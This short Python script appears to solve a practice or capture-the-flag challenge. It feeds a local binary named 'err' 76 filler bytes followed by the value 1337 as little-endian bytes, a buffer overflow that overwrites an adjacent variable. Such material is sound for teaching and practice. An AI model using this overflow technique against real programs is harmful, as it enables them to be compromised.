import subprocess, os
os.chdir(os.path.dirname(os.path.abspath(__file__)))
p = b'A' * 76 + (1337).to_bytes(4, 'little') + b'\n'
r = subprocess.run(['./err'], input=p, capture_output=True)
print(r.stdout.decode(errors='replace'))
print(r.stderr.decode(errors='replace'))
